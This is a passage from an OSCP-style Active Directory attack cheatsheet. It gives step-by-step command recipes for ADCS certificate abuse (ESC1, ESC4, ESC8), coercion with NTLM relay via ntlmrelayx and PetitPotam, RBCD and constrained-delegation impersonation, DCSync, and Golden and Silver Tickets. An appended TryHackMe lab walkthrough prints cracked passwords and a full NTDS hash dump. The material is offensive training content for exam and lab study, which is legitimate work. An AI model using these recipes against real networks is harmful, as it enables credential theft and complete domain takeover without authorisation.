| **ESC8** ⭐ | CA runs **HTTP(S) web enrollment** (`certsrv`) and no channel binding | Coerce the DC to auth, **NTLM-relay it to the web endpoint**, get a cert *as the DC* → DCSync. Ties into 6d. |
| **ESC9** | Target cert has **no security extension** + weak UPN mapping | Impersonate via `altSecurityIdentities`/UPN swap. |
| **ESC10** | **Weak cert mapping** registry on the DC | Similar to ESC9 — map your cert to a privileged account. |
| **ESC11** | CA's **RPC enrollment (ICPR)** lacks packet privacy | Relay NTLM to the RPC interface (ntlmrelayx `-t rpc://`). |
| **ESC12** | CA private key stored on a **YubiHSM**, PIN in the registry; you have **shell/admin on the CA host** | Recover the PIN → use the CA key to forge certs for any user. |
| **ESC13** | A template is **linked to an issuance policy tied to a privileged group** | The issued cert grants that group's rights. |
| **ESC14** | You can write **`altSecurityIdentities`** on a target | Explicitly map your cert → impersonate them. |
| **ESC15 (EKUwu)** | **v1 templates** allow app-policy injection | Inject a client-auth/agent policy the template didn't intend. |
| **ESC16** | CA-wide **missing security extension** | Broad impersonation across the environment. |

> ⭐ = highest OSCP probability. If `certipy find` shows ESC1 or ESC8, that's very likely your intended domain-takeover path.

**ESC1 recipe (the one to memorise):**

```bash
# 1) request a cert for a vulnerable template, naming Administrator as the SAN:
certipy req -u <USER>@<DOMAIN> -p '<PASS>' -dc-ip <DC_IP> \
  -ca '<CA_NAME>' -template '<VULN_TEMPLATE>' -upn administrator@<DOMAIN>
# → administrator.pfx

# 2) use the cert to auth → get Administrator's NT hash + a TGT:
certipy auth -pfx administrator.pfx -dc-ip <DC_IP>
# → prints hash:  then Pass-the-Hash (Phase 5a) or use the TGT
```

**ESC4 recipe (you control the template):** make it vulnerable, then run ESC1:

```bash
certipy template -u <USER>@<DOMAIN> -p '<PASS>' -template <TEMPLATE> -write-default-configuration
# ...then the two ESC1 commands above, finally restore with -write-default-configuration again
```

**ESC8 recipe:** this is a *coercion + relay* attack — see **6d**, target = `http://<CA>/certsrv/certfnsh.asp`.

`↳ ALT [OSCP-OK]`: from a Windows foothold use **Certify.exe** (`Certify.exe find /vulnerable`, `Certify.exe request /ca:.. /template:.. /altname:administrator`) + `Rubeus asktgt /certificate:`. Or fully manual with `certreq.exe`/`certutil.exe`.

> ⚠️ Clock skew breaks PKINIT: `KRB_AP_ERR_SKEW` → `sudo ntpdate <DC_IP>` (or `sudo rdate -n <DC_IP>`) before `certipy auth`.

### 6d. Coercion + NTLM Relay (ntlmrelayx) `[OSCP-OK]`

**The idea in two steps:**

1. **Coerce** — trick a Windows machine (even the **DC**) into authenticating to *your* Kali box. You don't learn its password; you capture its *authentication attempt*.
2. **Relay** — immediately forward ("relay") that authentication to **another** service with `ntlmrelayx.py`, so that service thinks *the victim machine* is logging in. You act with the victim's privileges.

**Precondition — SMB signing must be OFF on the service you relay to.** Signing makes the relayed session fail a tamper check.

- This is exactly the `signing:True`/`False` line from `nxc smb` in Phase 1. **`signing:False` = relay is possible.**
- If SMB signing is ON everywhere, **relay to a non-SMB service instead** — LDAP/LDAPS or the **ADCS web endpoint (ESC8)**, which don't enforce SMB signing.

**Step A — start the relay listener (pick a target):**

```bash
# relay to LDAPS → set RBCD / add a computer / dump domain info:
impacket-ntlmrelayx -t ldaps://<DC_IP> --delegate-access --no-dump -smb2support
# relay to the ADCS web enrollment → ESC8, get a DC certificate:
impacket-ntlmrelayx -t http://<CA_IP>/certsrv/certfnsh.asp --adcs --template DomainController -smb2support
# relay to SMB on another host (signing off) → execute a command:
impacket-ntlmrelayx -t smb://<VICTIM2> -smb2support -c 'whoami'
```

- `-t` where the captured auth gets forwarded · `--delegate-access` auto-configures RBCD for you · `--adcs` drives the cert request · `-smb2support` accept SMB2 clients.

**Step B — coerce a victim to authenticate to you** (run while ntlmrelayx listens):

```bash
coercer coerce -u <USER> -p '<PASS>' -t <VICTIM_DC> -l <ATTACKER_IP>   # tries many methods
# single-method classics:
petitpotam.py -u <USER> -p <PASS> <ATTACKER_IP> <VICTIM_DC>            # MS-EFSR (EfsRpcOpenFileRaw)
printerbug.py <DOMAIN>/<USER>:<PASS>@<VICTIM_DC> <ATTACKER_IP>         # MS-RPRN (spooler)
dementor.py <ATTACKER_IP> <VICTIM_DC> -u <USER> -p <PASS>             # MS-RPRN variant
```

- Each abuses a different RPC that makes the target "go fetch a file" from your IP → it authenticates to you → ntlmrelayx forwards it.

**End-to-end example (DC takeover via relay → RBCD):**

```
ntlmrelayx -t ldaps://DC --delegate-access  →  coercer ... -t DC -l you
   → ntlmrelayx adds a computer acct & sets RBCD so YOUR computer can impersonate on the DC
   → getST -spn cifs/dc.<DOMAIN> -impersonate Administrator '<DOMAIN>/FAKE$:pass'
   → export KRB5CCNAME=Administrator.ccache ; psexec -k -no-pass Administrator@dc.<DOMAIN>
```

`↳ ALT`: `responder -I <iface>` to *poison* broadcast name resolution (LLMNR/NBT-NS) and catch hashes/relay them when you can't coerce a specific host. (Set `SMB`/`HTTP` to `Off` in `Responder.conf` when pairing with ntlmrelayx so it doesn't grab the auth first.)

### 6e. Delegation / RBCD `[OSCP-OK]`

**Delegation** is a legit feature: a service is allowed to act *on your behalf* to reach another service (e.g. a web front-end fetching your files from a back-end). Three flavours, all abusable to impersonate (usually Administrator):

**1) Unconstrained delegation** — the host can impersonate *anyone* who authenticates to it, because it caches their full TGT.

```
Attack: coerce the DC (6d) to authenticate to the unconstrained host you control,
        then extract the DC's TGT from memory and reuse it.
Tools:  Rubeus.exe monitor /interval:1   (Windows)  ·  krbrelayx.py (Linux)
```

**2) Constrained delegation (S4U)** — an account may delegate only to *specific* SPNs. If you control such an account, you can ask the KDC for a ticket to one of those SPNs **as any user**:

```bash
impacket-getST -spn cifs/target.<DOMAIN> -impersonate Administrator \
  <DOMAIN>/<DELEG_ACCT>:'<PASS>' -dc-ip <DC_IP>
export KRB5CCNAME=Administrator.ccache
impacket-psexec -k -no-pass Administrator@target.<DOMAIN>
```

**3) Resource-Based Constrained Delegation (RBCD)** — the modern favourite. If you can **write** to a computer object (`GenericWrite`/`GenericAll` on it — BloodHound shows this), you grant *an account you control* the right to impersonate anyone **on that computer**:

```bash
# (i) you need a computer account you control. Make one (default: any user may add 10):
impacket-addcomputer <DOMAIN>/<USER>:'<PASS>' -computer-name 'EVIL$' -computer-pass 'Evil123!' -dc-ip <DC_IP>

# (ii) set RBCD: allow EVIL$ to act on behalf of others on the TARGET computer:
impacket-rbcd -delegate-from 'EVIL$' -delegate-to '<TARGET_COMPUTER>$' -action write \
  <DOMAIN>/<USER>:'<PASS>' -dc-ip <DC_IP>
#   ↳ ALT: bloodyAD -u <USER> -p <PASS> -d <DOMAIN> --host <DC_IP> add rbcd <TARGET_COMPUTER>$ EVIL$

# (iii) impersonate Administrator to a service on the target:
impacket-getST -spn cifs/<TARGET_COMPUTER>.<DOMAIN> -impersonate Administrator \
  <DOMAIN>/'EVIL$':'Evil123!' -dc-ip <DC_IP>
export KRB5CCNAME=Administrator.ccache
impacket-psexec -k -no-pass Administrator@<TARGET_COMPUTER>.<DOMAIN>    # SYSTEM on the target
```

`↳ ALT` from Windows: PowerView `Set-ADComputer <target> -PrincipalsAllowedToDelegateToAccount EVIL$` + `Rubeus s4u`.

### 6f. DCSync — ask the DC for every hash `[OSCP-OK]`

**Why it works:** the rights `DS-Replication-Get-Changes` + `GetChanges-All` on the domain object let a principal request password data over **MS-DRSR**, the *legitimate* DC-to-DC replication protocol. No exploit, no logon on the DC. Accounts that often have it: Domain Admins, backup/replication service accounts, and anything BloodHound's `GetChangesAll` query returned.

```bash
# everything:
impacket-secretsdump <DOMAIN>/<USER>:'<PASS>'@<DC_IP>
# just the admin (faster / dodges a flaky full dump):
impacket-secretsdump <DOMAIN>/<USER>:'<PASS>'@<DC_IP> -just-dc-user Administrator
# with a hash instead of a password:
impacket-secretsdump <DOMAIN>/<USER>@<DC_IP> -hashes :<NT_HASH>
```

**Reading the dump:**

- Format `user:RID:LM:NT:::`. `aad3b435...` LM = empty placeholder, ignore. **Field 4 = NT hash = Pass-the-Hash material.**
- `rpc_s_access_denied` *before* "Dumping Domain Credentials" is **cosmetic** (a failed SAM attempt; DRSUAPI still worked).
- **`krbtgt` hash = Golden Ticket material** (Phase 7).
- **Cross-compare all NT hashes** — identical hash = reused password = possibly another DA-equivalent account.

`↳ ALT` Windows: `mimikatz # lsadump::dcsync /domain:<DOMAIN> /user:Administrator`

> ✅ **You now hold the Administrator NT hash** → Pass-the-Hash to the DC (Phase 5a) → `nt authority\system`. Domain owned.

---

## Phase 7 — Domain Dominance & Persistence

- **Full NTDS dump** (every credential in the domain) — for the report and for finding reused passwords:

  ```bash
  impacket-secretsdump <DOMAIN>/Administrator@<DC_IP> -hashes :<NT_HASH> -just-dc
  ```

- **Golden Ticket** — the `krbtgt` hash lets you forge a TGT for *any* user, valid until krbtgt is rotated twice:

  ```bash
  impacket-ticketer -nthash <KRBTGT_NT> -domain-sid <SID> -domain <DOMAIN> Administrator
  export KRB5CCNAME=Administrator.ccache
  impacket-psexec -k -no-pass Administrator@dc.<DOMAIN>
  ```
  - Get `<SID>` from any dump (`lookupsid.py`, or the RID-less prefix of a user SID).

- **Silver Ticket** — forge a TGS for *one* service using that service account's hash (stealthier, no DC contact): `impacket-ticketer -nthash <SVC_HASH> -domain-sid <SID> -domain <DOMAIN> -spn cifs/<host> Administrator`.

- **Report narrative:** at each step, name the one fix that breaks the chain (enable SMB signing, remove `DONT_REQUIRE_PREAUTH`, fix the ESC1 template, rotate `krbtgt` twice, remove the stray ACL). One fix anywhere kills the whole chain — that framing is what graders and clients want.

---

## Kill-chain recap (the exam shape)

1. **nmap** → DC vs client? (88/389/445 = DC)
2. **Foothold on a client** — web/service exploit, or null-session→users.txt→AS-REP/spray for a first cred.
3. **Local privesc** on that client (SeImpersonate→PrintSpoofer is the #1 win) → SYSTEM.
4. **Harvest** LSASS/SAM → more users' hashes & tickets.
5. **Enumerate** the domain early with **BloodHound** → where am I admin, what ACLs can I spend.
6. **Lateral move** by reusing creds (PtH / overpass / PtT) → harvest again, ladder up.
7. **Domain privesc** — pick from Kerberoast / ACL abuse / **ADCS ESC1/ESC8** / coercion+relay / RBCD / DCSync.
8. **DCSync** the Administrator (and krbtgt) → **PtH to the DC** → SYSTEM → objectives + Golden Ticket.

---

## Appendix A — Windows shell survival kit

`psexec` drops you in `C:\Windows\system32` (noisy — ignore it).

```cmd
whoami                               :: confirm identity (hope for nt authority\system)
whoami /priv                         :: SeImpersonate here = Potato (Phase 2)
cd C:\Users                          :: profiles live here; flags on Desktops
dir C:\Users\*.txt /s /b             :: /s recurse, /b clean paths — go straight for the flag
type C:\Users\Administrator\Desktop\root.txt
```

| Linux | Windows | Purpose |
| --- | --- | --- |
| `cat file` | `type file` | read a file |
| `ls` | `dir` | list directory |
| `pwd` | `cd` (no args) | current dir |
| `grep` | `findstr "text" file` | search contents |
| `find / -name` | `dir C:\ /s /b \| findstr name` | locate files |

> ⚠️ Windows hides known extensions — a flag shown as `user.txt` may be `user.txt.txt` on disk. `dir` first, `type` the real name.

---

## Appendix B — If you get stuck (triage)

| Symptom | Cause | Fix |
| --- | --- | --- |
| `KDC_ERR_WRONG_REALM` | fed NetBIOS name to Kerberos | use FQDN from `nxc smb` header + `/etc/hosts` |
| kerbrute / GetNPUsers DNS fail | no local DNS | raw IP via `--dc` / `-dc-ip` / `-ns` |
| `KRB_AP_ERR_SKEW` | clock drift (kills PKINIT/certipy auth) | `sudo ntpdate <DC_IP>` |
| `--shares` ACCESS_DENIED anonymously | anon auth ≠ authorization | normal — enum shares later with creds |
| RID brute stops ~1000 | range too small | `--rid-brute 4000` |
| `cut: delimiter must be a single character` | `cut -d'\\'` = 2 chars | split with `awk -F'\\\\'` |
| psexec fails with valid creds | not local admin | check `(Pwn3d!)`; privilege lives in ACLs/SPNs/ADCS |
| `-M lsassy` / lsassy ACCESS_DENIED | not local admin on that host | DCSync/WinRM rights ≠ LSASS access — get local admin first |
| lsassy returns nothing | no privileged logons here, or Cred Guard/RunAsPPL/EDR | try a host where a DA has a session |
| hashcat won't parse Kerberos hash | wrong etype mode | AS-REP `$23$`→18200 `$18$`→19900; TGS `$23$`→13100 `$18$`→19700 |
| decoded creds still look like base64 | double-encoded | pipe `base64 -d` again |
| BloodHound DCSync query empty | CE didn't synth edge from bloodhound-python | query raw `GetChangesAll`/`GetChanges` |
| BH search finds nothing | searched short name | use full `USER@DOMAIN.LOCAL` |
| ntlmrelayx: relay fails, "signing required" | SMB signing on | relay to LDAPS or ADCS (ESC8), not SMB |
| coercion gives no callback | method patched/blocked | try another: coercer tries all; or `responder` poisoning |
| `certipy find` shows nothing vulnerable | no ADCS, or your user can't enroll | not the path — pivot to Kerberoast/ACL/relay |
| getST `KDC_ERR_BADOPTION` on RBCD | RBCD not set / wrong SPN | re-check `rbcd -action read`; SPN must exist (`cifs/host.fqdn`) |
| everything suddenly breaks | lab reset → new IP | update commands + `/etc/hosts`, re-verify creds |

---

## Appendix C — Worked example: THM "Attacktive Directory" (zero-to-DA lab)

> This is the original cheatsheet's walkthrough, preserved as a *single-box lab example*. It's a clean "DC from zero" chain — great for learning the primitives, but remember the **exam** looks like the main body above (client → privesc → pivot), not this.

**Target:** realm `spookysec.local` (NetBIOS `THM-AD`), host `ATTACKTIVEDIREC` (Server 2019).

**The chain:**

1. `nmap` → 88/389/445 ⇒ DC.
2. `nxc smb <IP> -u '' -p '' --rid-brute 4000` → `users.txt`; true realm `spookysec.local` from the header → `/etc/hosts`.
3. `kerbrute userenum -d spookysec.local --dc <IP> users.txt` → validated users **+ auto-dumped `svc-admin` AS-REP hash**.
4. `impacket-GetNPUsers spookysec.local/ -usersfile users.txt -dc-ip <IP> -no-pass -format hashcat` → `hashcat -m 18200` → **`svc-admin : management2005`**.
5. `smbclient //<IP>/backup -U svc-admin` → `backup_credentials.txt` → `base64 -d` → **`backup : backup2517860`**.
6. `backup` holds replication rights → `impacket-secretsdump spookysec.local/backup:backup2517860@<IP>` → **full NTDS (DCSync)**.
7. PtH: `impacket-psexec Administrator@<IP> -hashes :0e0363213e37b94221497260b0bcb4fc` → SYSTEM → flags on `svc-admin` (`user.txt.txt`) and `Administrator` Desktops.

**Captured credentials**

| Account | Secret | Source |
| --- | --- | --- |
| `svc-admin` | `management2005` | AS-REP roast → hashcat 18200 |
| `backup` | `backup2517860` | `backup` share → base64 |
| `Administrator` | NT `0e0363213e37b94221497260b0bcb4fc` | DCSync |

**Key NT hashes**

| Account | NT hash |
| --- | --- |
| Administrator | `0e0363213e37b94221497260b0bcb4fc` |
| krbtgt | `0e2eb8158c27bed09861033026be4c21` |
| svc-admin | `fc0f1e5359e372aa1f69147375ba6809` |
| backup | `19741bde08e135f4b40f1ca9aab45538` |

**Full NTDS dump (NTLM section)**

```
Administrator:500:aad3b435b51404eeaad3b435b51404ee:0e0363213e37b94221497260b0bcb4fc:::
Guest:501:aad3b435b51404eeaad3b435b51404ee:31d6cfe0d16ae931b73c59d7e0c089c0:::
krbtgt:502:aad3b435b51404eeaad3b435b51404ee:0e2eb8158c27bed09861033026be4c21:::
spookysec.local\skidy:1103:aad3b435b51404eeaad3b435b51404ee:5fe9353d4b96cc410b62cb7e11c57ba4:::
spookysec.local\breakerofthings:1104:aad3b435b51404eeaad3b435b51404ee:5fe9353d4b96cc410b62cb7e11c57ba4:::
spookysec.local\james:1105:aad3b435b51404eeaad3b435b51404ee:9448bf6aba63d154eb0c665071067b6b:::
spookysec.local\optional:1106:aad3b435b51404eeaad3b435b51404ee:436007d1c1550eaf41803f1272656c9e:::
spookysec.local\sherlocksec:1107:aad3b435b51404eeaad3b435b51404ee:b09d48380e99e9965416f0d7096b703b:::
spookysec.local\darkstar:1108:aad3b435b51404eeaad3b435b51404ee:cfd70af882d53d758a1612af78a646b7:::
spookysec.local\Ori:1109:aad3b435b51404eeaad3b435b51404ee:c930ba49f999305d9c00a8745433d62a:::
spookysec.local\robin:1110:aad3b435b51404eeaad3b435b51404ee:642744a46b9d4f6dff8942d23626e5bb:::
spookysec.local\paradox:1111:aad3b435b51404eeaad3b435b51404ee:048052193cfa6ea46b5a302319c0cff2:::
spookysec.local\Muirland:1112:aad3b435b51404eeaad3b435b51404ee:3db8b1419ae75a418b3aa12b8c0fb705:::
spookysec.local\horshark:1113:aad3b435b51404eeaad3b435b51404ee:41317db6bd1fb8c21c2fd2b675238664:::
spookysec.local\svc-admin:1114:aad3b435b51404eeaad3b435b51404ee:fc0f1e5359e372aa1f69147375ba6809:::
spookysec.local\backup:1118:aad3b435b51404eeaad3b435b51404ee:19741bde08e135f4b40f1ca9aab45538:::
spookysec.local\a-spooks:1601:aad3b435b51404eeaad3b435b51404ee:0e0363213e37b94221497260b0bcb4fc:::
ATTACKTIVEDIREC$:1000:aad3b435b51404eeaad3b435b51404ee:e9c38f54e20a76d85b9455657f363193:::
```

*(AES keys also captured in raw logs. User hashes persist across resets; the machine-account hash differs.)*

---

## Tool cheat-reference (modern ▶ / classic ↳)

| Job | ▶ Modern | ↳ Classic / manual | Tag |
| --- | --- | --- | --- |
| Port scan | `rustscan` (→ pipes to nmap) | `nmap -p-` | OSCP-OK |
| SMB/LDAP swiss-army | `netexec (nxc)` | `crackmapexec`, `smbclient`, `rpcclient` | OSCP-OK |
| Legacy RPC enum | `enum4linux-ng` | `enum4linux` | OSCP-OK |
| User enum (Kerberos) | `kerbrute` | `GetNPUsers` loop | OSCP-OK |
| Domain mapping | `bloodhound-python` + CE | `SharpHound.exe`, PowerView | OSCP-OK |
| LSASS dump | `nxc -M lsassy` / `lsassy` | `mimikatz`, `comsvcs MiniDump`+`pypykatz` | OSCP-OK |
| ACL abuse | `bloodyAD` | `net rpc`, `rpcclient`, PowerView | OSCP-OK |
| Shadow creds | `certipy shadow` | `pywhisker` + PKINITtools | OSCP-OK |
| ADCS | `certipy` | `Certify.exe` + `Rubeus` | OSCP-OK |
| Coercion | `coercer` | `petitpotam.py`, `printerbug.py` | OSCP-OK |
| Relay | `impacket-ntlmrelayx` | `responder` (poisoning) | OSCP-OK |
| Delegation/RBCD | `impacket-getST`/`rbcd`/`addcomputer`, `bloodyAD` | PowerView + `Rubeus s4u` | OSCP-OK |
| DCSync / NTDS | `impacket-secretsdump` | `mimikatz lsadump::dcsync` | OSCP-OK |
| Exec / PtH | `impacket-psexec/wmiexec`, `evil-winrm` | `smbexec`, `atexec` | OSCP-OK |
| Tickets (Windows) | `Rubeus` | `mimikatz kerberos::` | OSCP-OK |
| Auto-exploit / local suggester | — | `metasploit` | ⚠️ EXAM-LIMITED (1 non-AD box) |
| Auto web exploitation | — | `sqlmap`, mass `nuclei`, scanners | ⛔ OFF-LIMITS on AD set |
